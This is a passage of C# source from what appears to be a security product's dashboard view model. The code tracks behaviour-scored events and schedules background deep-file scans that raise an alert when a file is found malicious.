            var appFamily = string.IsNullOrWhiteSpace(ev.AppFamily) ? "unknown" : ev.AppFamily.Trim();
            var verdict = score.HighConfidence ? "HIGH CONF" : (score.Advisory ? "ADVISORY" : "CLEAR");
            var detail = NeuralBehaviorFeatureExtractor.RedactText(ev.Text, 140);
            var eventRow = new NeuralScoredEventRow(
                nowUtc,
                ev.EntityId,
                surfaceLabel,
                appFamily,
                verdict,
                IsClear: !score.Advisory && !score.HighConfidence,
                IsAdvisory: score.Advisory && !score.HighConfidence,
                HighConfidence: score.HighConfidence,
                score.RiskScore,
                score.LatencyMs,
                detail);

            RecentScoredEvents.Insert(0, eventRow);
            while (RecentScoredEvents.Count > MaxRecentScoredEvents)
            {
                RecentScoredEvents.RemoveAt(RecentScoredEvents.Count - 1);
            }

            SelectedScoredEvent ??= eventRow;

            var entityKey = string.IsNullOrWhiteSpace(ev.EntityId) ? appFamily : ev.EntityId;
            _entityAppPaths.TryGetValue(entityKey, out var knownAppPath);
            if (_trackedEntityMap.TryGetValue(entityKey, out var existing))
            {
                var updated = existing with
                {
                    EventsCount = existing.EventsCount + 1,
                    LastSurfaceLabel = surfaceLabel,
                    MaxRiskScore = Math.Max(existing.MaxRiskScore, score.RiskScore),
                    HasAlert = existing.HasAlert || score.Advisory || score.HighConfidence,
                    LastSeenUtc = nowUtc,
                    AppPath = !string.IsNullOrWhiteSpace(knownAppPath) ? knownAppPath : existing.AppPath,
                };
                _trackedEntityMap[entityKey] = updated;
                var idx = TrackedEntities.IndexOf(existing);
                if (idx > 0)
                {
                    TrackedEntities.Move(idx, 0);
                    TrackedEntities[0] = updated;
                }
                else if (idx == 0)
                {
                    TrackedEntities[0] = updated;
                }
                else
                {
                    TrackedEntities.Insert(0, updated);
                }

                if (ReferenceEquals(SelectedTrackedEntity, existing))
                {
                    SelectedTrackedEntity = updated;
                }
            }
            else
            {
                var created = new NeuralTrackedEntityRow(
                    entityKey,
                    appFamily,
                    EventsCount: 1,
                    LastSurfaceLabel: surfaceLabel,
                    MaxRiskScore: score.RiskScore,
                    HasAlert: score.Advisory || score.HighConfidence,
                    LastSeenUtc: nowUtc,
                    AppPath: knownAppPath);
                _trackedEntityMap[entityKey] = created;
                TrackedEntities.Insert(0, created);
                SelectedTrackedEntity ??= created;
                while (TrackedEntities.Count > MaxTrackedEntitiesDisplayed)
                {
                    var dropped = TrackedEntities[^1];
                    TrackedEntities.RemoveAt(TrackedEntities.Count - 1);
                    _trackedEntityMap.Remove(dropped.EntityId);
                    _entityAppPaths.TryRemove(dropped.EntityId, out _);
                }
            }
        }

        if (processed > 0)
        {
            EventsScoredText = Math.Max(_lastHealthEventsScored, _localEventsScored)
                .ToString("N0", CultureInfo.InvariantCulture);
            TrackedEntitiesText = $"{Math.Max(_lastHealthTrackedEntities, TrackedEntities.Count):N0} / 4,096";
            if (lastLatencyMs > 0f && (LatencyP50Text is "—" or "< 2 ms"))
            {
                LatencyP50Text = $"{lastLatencyMs:0.0} ms";
            }

            OnPropertyChanged(nameof(HasRecentScoredEvents));
            OnPropertyChanged(nameof(HasNoRecentScoredEvents));
            OnPropertyChanged(nameof(ScoredEventsTabLabel));
            OnPropertyChanged(nameof(HasTrackedEntities));
            OnPropertyChanged(nameof(HasNoTrackedEntities));
            OnPropertyChanged(nameof(TrackedEntitiesTabLabel));
            OnPropertyChanged(nameof(CompactMetricsText));

            var nowUtc = DateTimeOffset.UtcNow;
            if (nowUtc - _lastLiveHealthRefreshUtc >= TimeSpan.FromSeconds(5))
            {
                _lastLiveHealthRefreshUtc = nowUtc;
                _ = RefreshHealthAsync();
            }
        }

        if (!_pendingScoredEvents.IsEmpty && Interlocked.CompareExchange(ref _scoredFlushScheduled, 1, 0) == 0)
        {
            _ = Task.Delay(150).ContinueWith(
                _ => Dispatcher.UIThread.Post(FlushPendingScoredEvents),
                CancellationToken.None,
                TaskContinuationOptions.None,
                TaskScheduler.Default);
        }
    }

    public void Activate()
    {
        if (NeuralEnabled && !_disposed)
        {
            _ = RefreshHealthAsync();
        }
    }

    public void Deactivate()
    {
    }

    internal static bool IsDisallowedUncOrDevicePath(string? path)
    {
        if (string.IsNullOrWhiteSpace(path))
        {
            return true;
        }

        var trimmed = path.Trim();
        if (trimmed.Length >= 2 && (trimmed[0] is '\\' or '/') && (trimmed[1] is '\\' or '/'))
        {
            return true;
        }

        if (trimmed.Length >= 3 && (trimmed[0] is '\\' or '/') && trimmed[1] == '?' && trimmed[2] == '?')
        {
            return true;
        }

        return false;
    }

    internal Task? TryScheduleAdvisoryCorroborationAsync(
        NormalizedBehaviorEvent ev,
        NeuralScoreResult score,
        NeuralFindingRow row,
        DateTimeOffset? nowOverrideUtc = null)
    {
        if (_disposed || score.HighConfidence || score.RiskScore < 0.55f || score.RiskScore >= 0.85f)
        {
            return null;
        }

        var candidatePath = !string.IsNullOrWhiteSpace(row.FilePath) ? row.FilePath : row.AppPath;
        if (string.IsNullOrWhiteSpace(candidatePath) ||
            IsDisallowedUncOrDevicePath(candidatePath) ||
            !Path.IsPathFullyQualified(candidatePath))
        {
            return null;
        }

        string fullPath;
        try
        {
            fullPath = Path.GetFullPath(candidatePath);
        }
        catch
        {
            return null;
        }

        if (IsDisallowedUncOrDevicePath(fullPath) || !Path.IsPathFullyQualified(fullPath))
        {
            return null;
        }

        if (LockTier.Core.Protection.ProtectedProcesses.IsOwnLockTierBinary(fullPath, row.ProcessId ?? 0) ||
            LockTier.Core.Protection.ProtectedProcesses.IsCriticalSystemProcess(row.AppFamily, fullPath) ||
            (ev.IsSignedBinary && (ev.IsSystemDir || IsSystemDirectoryPath(fullPath))))
        {
            return null;
        }

        var nowUtc = nowOverrideUtc ?? DateTimeOffset.UtcNow;
        if (_advisoryCorroborationCooldowns.TryGetValue(fullPath, out var until) && until > nowUtc)
        {
            return null;
        }

        // Concurrency 1: drop immediately if another advisory corroboration scan is already running.
        bool acquired;
        try
        {
            acquired = _advisoryCorroborationGate.Wait(0);
        }
        catch (ObjectDisposedException)
        {
            return null;
        }

        if (!acquired)
        {
            return null;
        }

        if (_advisoryCorroborationCooldowns.Count > 256)
        {
            foreach (var kv in _advisoryCorroborationCooldowns)
            {
                if (kv.Value <= nowUtc)
                {
                    _advisoryCorroborationCooldowns.TryRemove(kv.Key, out _);
                }
            }
        }

        _advisoryCorroborationCooldowns[fullPath] = nowUtc.AddMinutes(10);

        var options = new DeepScanOptions
        {
            EntityId = ev.EntityId,
            ProcessId = row.ProcessId,
            ProcessName = row.RecordedProcessName ?? row.AppFamily,
            EnableCirclNsrl = true,
            EnableYaraAndEmber = true,
            EnableOsAv = false,
        };

        return Task.Run(async () =>
        {
            try
            {
                if (_disposed ||
                    StorageSafety.IsReparsePointInPath(fullPath) ||
                    !File.Exists(fullPath) ||
                    LockTier.Core.Protection.ProtectedProcesses.IsIgnored(fullPath))
                {
                    return;
                }

                using var timeoutCts = CancellationTokenSource.CreateLinkedTokenSource(_advisoryCorroborationCts.Token);
                timeoutCts.CancelAfter(TimeSpan.FromSeconds(20));

                DeepScanResult result;
                if (AdvisoryDeepScanOverrideForTests is not null)
                {
                    result = await AdvisoryDeepScanOverrideForTests(fullPath, options, timeoutCts.Token).ConfigureAwait(false);
                }
                else
                {
                    var scanner = GetOrCreateAdvisoryDeepScanner();
                    if (scanner is null)
                    {
                        return;
                    }

                    result = await scanner.ScanFileAsync(fullPath, options, timeoutCts.Token).ConfigureAwait(false);
                }

                if (!_disposed && result.Verdict == DeepScanVerdict.Malicious)
                {
                    Dispatcher.UIThread.Post(() =>
                    {
                        if (_disposed) return;
                        LockTierAlertService.Show(
                            $"Deep Scanner corroborated threat ({Path.GetFileName(fullPath)})",
                            result.Explanation,
                            onOpen: () => OpenFindingFromAlert(row),
                            page: typeof(LockTierNeuralDashboardPageViewModel),
                            critical: true);
                    });
                }
            }
            catch
            {
                // Background corroboration is strictly best-effort and must never surface unhandled exceptions.
            }
            finally
            {
                try
                {
                    _advisoryCorroborationGate.Release();
                }
                catch (ObjectDisposedException)
                {
                }
            }
        });
    }

    private DeepFileScannerEngine? GetOrCreateAdvisoryDeepScanner()
    {
        lock (_advisoryScannerSync)
        {
            if (_disposed)
            {
                return null;
            }

            return _advisoryDeepScanner ??= new DeepFileScannerEngine(
                neuralClient: _client,
                isAllowedSha256: _quarantine.IsAllowedHash);
        }
    }

    public void Dispose()
    {
        if (_disposed) return;
        _disposed = true;
        _client.FindingRaised -= OnFindingRaised;
        _client.EventScored -= OnEventScored;
        try { _advisoryCorroborationCts.Cancel(); } catch { }
        try { _advisoryCorroborationCts.Dispose(); } catch { }
        lock (_advisoryScannerSync)
        {
            _advisoryDeepScanner?.Dispose();
            _advisoryDeepScanner = null;
        }
        try { _advisoryCorroborationGate.Dispose(); } catch { }
        _client.Dispose();
    }
}
